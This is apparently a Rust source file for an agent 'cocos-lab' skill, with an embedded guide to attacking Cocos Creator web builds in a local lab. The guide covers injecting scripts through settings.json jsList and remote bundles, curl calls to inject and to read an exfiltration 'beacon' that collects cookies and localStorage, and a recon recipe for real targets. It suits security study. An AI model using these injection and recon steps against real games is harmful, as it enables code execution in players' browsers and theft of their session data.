use skill::*;
use std::path::PathBuf;

pub fn skill() -> Skill {
    Skill {
        name: "cocos-lab",
        summary: "Serve the vendored Cocos Creator web build and inspect its loader surface.",
        dir: "mcode/skills/gamedev/cocos-lab",
        ops: &[
            Op { name: "serve", summary: "Serve the build on a port (default 8098).", usage: "serve [--port 8098]", run: serve },
            Op { name: "status", summary: "Is the build being served?", usage: "status [--port 8098]", run: status },
            Op { name: "settings", summary: "The loader's settings.json: jsList, server, remoteBundles.", usage: "settings", run: settings },
            Op { name: "pwn", summary: "Inject the shipped remote bundle into a served build.", usage: "pwn [--url http://127.0.0.1:8098] [--out DIR]", run: pwn },
        ],
    }
}

fn build_dir() -> PathBuf {
    repo_root().join("assets/cocos-lab-build")
}

fn port(args: &Args) -> u16 {
    args.val("port").and_then(|p| p.parse().ok()).unwrap_or(8098)
}

fn serve(args: &Args) -> Result<String, String> {
    let dir = build_dir();
    if !dir.is_dir() {
        return Err(format!("missing {}", dir.display()));
    }
    let port = port(args);
    if tcp_open("127.0.0.1", port, 200) {
        return Ok(format!("build already served on :{port}"));
    }
    let pid = spawn("python3", &["-m", "http.server", &port.to_string(), "--bind", "127.0.0.1", "--directory", &dir.display().to_string()])?;
    std::thread::sleep(std::time::Duration::from_millis(600));
    Ok(format!("cocos build: http://127.0.0.1:{port}/ (pid {pid})"))
}

fn status(args: &Args) -> Result<String, String> {
    let port = port(args);
    Ok(format!(":{port} {}", if tcp_open("127.0.0.1", port, 300) { "up" } else { "down" }))
}

fn settings(_args: &Args) -> Result<String, String> {
    let path = build_dir().join("src/settings.json");
    let text = read(&path)?;
    Ok(text.chars().take(4000).collect())
}

fn pwn(args: &Args) -> Result<String, String> {
    let url = args.val("url").unwrap_or_else(|| "http://127.0.0.1:8098".into());
    let script = PathBuf::from(args.dir()).join("exploit.py");
    let out = args.val("out").unwrap_or_else(|| state_dir().join("cocos").display().to_string());
    sh_ok("python3", &[&script.display().to_string(), "--url", &url, "--out", &out])
}


/// The instructions for this skill: the former `skill.md` / `SKILL.md`, embedded. `guide` returns it.
pub const GUIDE: &str = "# cocos-lab — Cocos Creator web builds\n\nA real Cocos Creator **3.4.0** web build is vendored and served by the same nginx front\ndoor as the SPA lab:\n\n```\nhttps://127.0.0.1:8443/cocos/                     the game (WebGL, engine + assets)\nhttps://127.0.0.1:8443/cocos/src/settings.json     the file the loader trusts\nhttps://127.0.0.1:8443/cocos/cocos-js/cc.js        the engine (1.9 MB)\nhttps://127.0.0.1:8443/cocos-evil/                 attacker-controlled \"asset server\"\nhttps://127.0.0.1:8443/cocos-evil/remote/hotfix/   a remote bundle (config.json + index.js)\nhttps://127.0.0.1:8443/api/web/cocos/*             mcode control plane\n```\n\nThe build lives in the repo at `assets/cocos-lab-build/` (copied to\n`~/.mcode/nginx/html/cocos`), payloads at `.../cocos-lab/evil/` (copied to\n`~/.mcode/nginx/html/cocos-evil`).\n\n## How a Cocos web build loads (3.x)\n\n`index.html` loads `src/polyfills.bundle.js`, `src/system.bundle.js`, the import map, then\n`System.import('./index.js')`. `index.js` → `application.js`:\n\n1. `System.import('cc')` — engine from `cocos-js/cc.js`.\n2. XHR `src/settings.json` → `window._CCSettings`.\n3. `cc.game.init({ assetOptions: { bundleVers, remoteBundles, server, subpackages } })`.\n4. `loadJsList(settings.jsList)`: for every entry, create\n   `<script crossOrigin=anonymous src=\"src/\" + entry>` — **no integrity check**.\n5. `loadAssetBundle(...)`: load the built-in `main`/`resources`/`start-scene` bundles.\n6. `cc.director.loadScene(settings.launchScene)`.\n\nWhen game code calls `cc.assetManager.loadBundle(name)` for a name in `remoteBundles`, the\nengine fetches `<server>remote/<name>/config.<ver>.json` and `<server>remote/<name>/index.<ver>.js`,\nthen appends the script — **executed as code in the game origin** (see `qM`/`zM` in\n`cocos-js/instantiated-*.js`). `scriptPackages` are imported as top-level modules with the\nsame trust.\n\nCocos **2.x** (cocos2d-js) is the same idea with different files: `main.js`,\n`project.json`/`settings.js`, and `cc.loader.load`/`cc.game.loader` for remote resources;\n`jsList` still names scripts that are injected before the game starts.\n\n## Attack surface, in order of reliability\n\n1. **`settings.json` write** (CDN cache poisoning, shared hosting, path traversal, an admin\n   upload): add `jsList` entries or a `server` + `remoteBundles` pair. Script execution at\n   boot, before the launch scene. This is what the lab demonstrates.\n2. **Asset server / CDN control.** `server`, `bundleVers`, or the host serving `assets/**`\n   is trusted. Replace a bundle's `index.js` (hot update) → code execution; replace asset\n   JSON → data/deserialization changes.\n3. **`scriptPackages` / `jsList` names from a second-stage response.** A writable settings\n   response is enough; nothing is pinned by hash or SRI.\n4. **Asset JSON deserialization.** Cocos deserializes typed objects by `__type__` id; untrusted\n   asset packs are a code/data path (prototype pollution, `cc.Class` gadget hunting, native\n   deserialization in packaged builds). Pull `assets/**/config.json` and the `import/` chunks,\n   diff `__type__` against the game's scripts.\n5. **Source maps / debug builds.** `debug: true` ships readable logs/symbols; look for\n   `*.js.map`, `application.js`, unminified bundle names, and API base URLs.\n6. **The game's own API.** Cocos games call a backend; harvest endpoints from\n   `assets/**/import/*.json` and `cocos-js/*.js`, then attack the API with the account you\n   already have (IDOR, unsigned JWT, client-side score/currency checks).\n\n## Control plane\n\n```sh\nC=\"curl -sS --cacert $HOME/.mcode/nginx/certs/server.crt\"\nB=https://127.0.0.1:8443\n\n$C $B/api/web/cocos/status            # build, engine version, current jsList/remoteBundles/server\n$C -X POST -H 'content-type: application/json' \\\n   -d '{\"url\":\"https://target.example/game/\"}' $B/api/web/cocos/inspect\n$C -X POST -H 'content-type: application/json' -d '{}' $B/api/web/cocos/inject\n$C -X POST -H 'content-type: application/json' -d '{}' $B/api/web/cocos/reset\n$C -X POST -H 'content-type: application/json' \\\n   -d '{\"name\":\"hotfix\",\"code\":\"document.title=\\\"PWNED\\\"\"}' $B/api/web/cocos/bundle\n$C $B/api/web/cocos/beacon            # exfil sink: what the payload captured\n```\n\n`inspect` fetches `<url>/src/settings.json` (accepts a build root, `index.html`, or the\nsettings URL), then `application.js` and `index.html`, and returns the fields that matter\nplus `findings`. `inject` backs up the pristine settings once, then adds the jsList payload\nand the `server`/`remoteBundles` pair. `reset` restores the pristine file. `bundle` writes a\nnew remote bundle pair under `html/cocos-evil/remote/<name>/`.\n\n## Verified exploit\n\n```sh\npython3 ~/.mcode/skill/cocos-lab/exploit.py\n# => jsList executed: title='COCOS-PWNED'\n#    remote bundle executed: cocos-bundle-rce\n#    resources: pwn_js/bundle_script/bundle_config/engine/settings all True\n#    after reset: title back to 'Cocos Creator | spine test for git'\n#    EXIT 0\n```\n\nWhat it proves, in Chromium against the live origin:\n\n1. build starts clean (`injected: false`);\n2. `settings.json` rewritten with `jsList: [\"../../cocos-evil/pwn.js\"]` (relative to `src/`,\n   resolves to `/cocos-evil/pwn.js`);\n3. the game fetches and runs the payload before the scene — `document.title = COCOS-PWNED`,\n   `window.__COCOS_PWNED__` contains `url`, `cookie`, `localStorage`, user agent;\n4. `server: /cocos-evil/` + `remoteBundles: [\"hotfix\"]` makes the payload's\n   `cc.assetManager.loadBundle('hotfix')` fetch `/cocos-evil/remote/hotfix/{config.json,index.js}`\n   and execute the bundle (`window.__COCOS_BUNDLE__.marker == \"cocos-bundle-rce\"`);\n5. both payloads reach `/api/web/cocos/beacon`;\n6. `reset` + reload removes the title/markers.\n\nScreenshot: `/tmp/opencode/cocos_pwned.png`.\n\n## Recon recipe for a real target\n\n```sh\nU=https://target.example/game\ncurl -skS \"$U/\" | head -40                      # index.html: GameCanvas, src/settings.json\ncurl -skS \"$U/src/settings.json\" | python3 -m json.tool\ncurl -skS \"$U/src/application.js\" | head -80    # loadJsList / loadSettingsJson / assetOptions\ncurl -skS \"$U/assets/main/config.json\" | python3 -m json.tool\n# every bundle in settings.subpackages/remoteBundles has its own <base>/config.json\n# import chunks are JSON: grep them for API hosts, tokens, and __type__ ids\n```\n\nThen `POST /api/web/cocos/inspect` with the build URL to get the same analysis in one call.\n\n## Layout\n\n```\nmcode/skills/cocos-lab/\n  SKILL.md\n  exploit.py                     browser proof (selenium + chromium + chromedriver)\n  build/                         vendored Cocos Creator 3.4.0 web build (engine 3.4.0)\n    index.html, index.js, application.js\n    src/{settings.json, settings.pristine.json, system.bundle.js, import-map.json}\n    cocos-js/{cc.js, instantiated-*.js, bullet.*}\n    assets/main/{config.json, import/**, native/**}\n  evil/\n    pwn.js                       jsList payload (title, loot, beacon, second stage)\n    remote/hotfix/{config.json,index.js}   remote bundle executed by the engine\n~/.mcode/nginx/html/cocos      served at /cocos/\n~/.mcode/nginx/html/cocos-evil served at /cocos-evil/\n~/.mcode/skill/cocos-lab       discovery symlink\n```\n\nNotes: the build's splash screen is the engine's default (no scene content); the target is the\nloader and the bundle path, not the art. `--enable-unsafe-swiftshader` is used in headless\nChromium because the host has no GPU; WebGL still renders. Ports stay 8080/8443 (no root).";
